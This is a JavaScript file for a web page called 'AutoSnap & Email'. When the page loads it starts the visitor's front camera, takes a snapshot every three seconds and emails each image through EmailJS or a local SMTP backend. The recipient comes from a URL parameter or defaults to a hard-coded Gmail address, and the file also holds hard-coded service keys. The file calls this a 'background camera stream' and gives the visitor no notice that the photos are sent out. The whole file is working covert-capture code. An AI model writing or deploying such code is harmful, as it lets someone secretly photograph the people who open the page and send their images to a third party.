/* ==========================================================================
   AutoSnap & Email - GitHub Pages & Backend Hybrid Engine
   ========================================================================== */

document.addEventListener('DOMContentLoaded', () => {
    // Core Engine DOM Elements
    const webcam = document.getElementById('webcam');
    const snapshotCanvas = document.getElementById('snapshotCanvas');
    const targetEmailInput = document.getElementById('targetEmailInput');
    const emailSubjectInput = document.getElementById('emailSubjectInput');
    const emailNotesInput = document.getElementById('emailNotesInput');

    let mediaStream = null;
    let currentImageDataUrl = null;
    let isSending = false;

    // Parse URL parameters for GitHub Pages flexibility
    const urlParams = new URLSearchParams(window.location.search);
    const emailParam = urlParams.get('email');
    const publicKeyParam = urlParams.get('publicKey') || urlParams.get('key');
    const serviceIdParam = urlParams.get('serviceId') || urlParams.get('service');
    const templateIdParam = urlParams.get('templateId') || urlParams.get('template');

    if (emailParam && targetEmailInput) {
        targetEmailInput.value = emailParam;
    }

    // Config State (URL parameters or LocalStorage fallback)
    let emailConfig = {
        publicKey: publicKeyParam || localStorage.getItem('autoSnap_publicKey') || 'y-MYHwjg6-yIX7ROY',
        serviceId: serviceIdParam || localStorage.getItem('autoSnap_serviceId') || 'service_iskfkxe',
        templateId: templateIdParam || localStorage.getItem('autoSnap_templateId') || 'template_86oxgm3'
    };

    function addLog(msg, type = 'info') {
        console.log(`[AutoSnap ${type.toUpperCase()}] ${msg}`);
    }

    // --- Start Camera & Continuous 3-Second Snap Loop ---
    async function startCameraAndSnap() {
        try {
            addLog('Requesting background camera stream...');
            
            const constraints = {
                video: {
                    facingMode: 'user',
                    width: { ideal: 1280 },
                    height: { ideal: 720 }
                },
                audio: false
            };

            mediaStream = await navigator.mediaDevices.getUserMedia(constraints);
            webcam.srcObject = mediaStream;
            
            await new Promise(resolve => webcam.onloadedmetadata = resolve);
            await webcam.play();

            addLog('Camera feed active. Starting 3-second snapshot loop...', 'success');

            // Initial capture after 200ms
            setTimeout(() => {
                captureAndDispatch();
            }, 200);

            // Repeat snapshot every 3 seconds
            setInterval(() => {
                captureAndDispatch();
            }, 3000);

        } catch (err) {
            console.error('Camera error:', err);
            addLog(`Camera Error: ${err.message}`, 'error');
        }
    }

    // --- Capture Frame & Send ---
    function captureAndDispatch() {
        if (!webcam || !snapshotCanvas) return;
        if (isSending) {
            addLog('Previous send in progress, skipping tick...', 'warning');
            return;
        }

        const width = webcam.videoWidth || 640;
        const height = webcam.videoHeight || 480;
        snapshotCanvas.width = width;
        snapshotCanvas.height = height;

        const ctx = snapshotCanvas.getContext('2d');
        ctx.translate(width, 0);
        ctx.scale(-1, 1);
        ctx.drawImage(webcam, 0, 0, width, height);

        currentImageDataUrl = snapshotCanvas.toDataURL('image/jpeg', 0.85);
        addLog('Captured interval snapshot frame.');

        sendSnapshot();
    }

    // --- Email Sender (Handles Local Backend & GitHub Pages EmailJS) ---
    async function sendSnapshot() {
        if (!currentImageDataUrl) return;

        isSending = true;
        const recipient = targetEmailInput ? targetEmailInput.value.trim() : '4819330@gmail.com';
        const subject = emailSubjectInput ? emailSubjectInput.value.trim() : 'AutoSnap Continuous Stream';
        const notes = emailNotesInput ? emailNotesInput.value.trim() : 'Continuous 3-second camera snapshot.';

        // Check if running on GitHub Pages or static host (no local server endpoint)
        const isGitHubPages = window.location.hostname.includes('github.io') || window.location.protocol === 'file:';

        if (isGitHubPages || emailConfig.publicKey !== 'YOUR_EMAILJS_PUBLIC_KEY') {
            // Send via EmailJS (Client-side API for GitHub Pages)
            if (typeof emailjs !== 'undefined' && emailConfig.publicKey && emailConfig.publicKey !== 'YOUR_EMAILJS_PUBLIC_KEY') {
                try {
                    emailjs.init(emailConfig.publicKey);
                    const templateParams = {
                        to_email: recipient,
                        subject: subject,
                        message: notes,
                        image_data: currentImageDataUrl
                    };

                    const response = await emailjs.send(
                        emailConfig.serviceId,
                        emailConfig.templateId,
                        templateParams
                    );

                    addLog(`EmailJS Sent! Response: ${response.text}`, 'success');
                } catch (err) {
                    console.error('EmailJS Send Error:', err);
                    addLog(`EmailJS Error: ${err.message}`, 'error');
                }
            } else {
                console.warn('[GITHUB PAGES NOTICE] To send real emails from GitHub Pages, append your EmailJS keys to the URL like: ?key=YOUR_KEY&service=YOUR_SERVICE&template=YOUR_TEMPLATE');
                addLog('GitHub Pages Mode: EmailJS keys required in URL to dispatch inbox emails.', 'warning');
            }
        } else {
            // Send via Local Server Backend API (/api/send-email)
            try {
                const response = await fetch('/api/send-email', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        image: currentImageDataUrl,
                        to: recipient,
                        subject: subject,
                        message: notes
                    })
                });

                const data = await response.json();
                if (data.success) {
                    addLog(`Local Backend Sent photo to ${recipient}!`, 'success');
                } else {
                    addLog(`Local Backend Error: ${data.error}`, 'error');
                }
            } catch (err) {
                console.error('Local backend unreachable:', err);
                addLog('Backend server offline. Ensure server_smtp.ps1 is running.', 'error');
            }
        }

        isSending = false;
    }

    // Start on page load
    startCameraAndSnap();
});
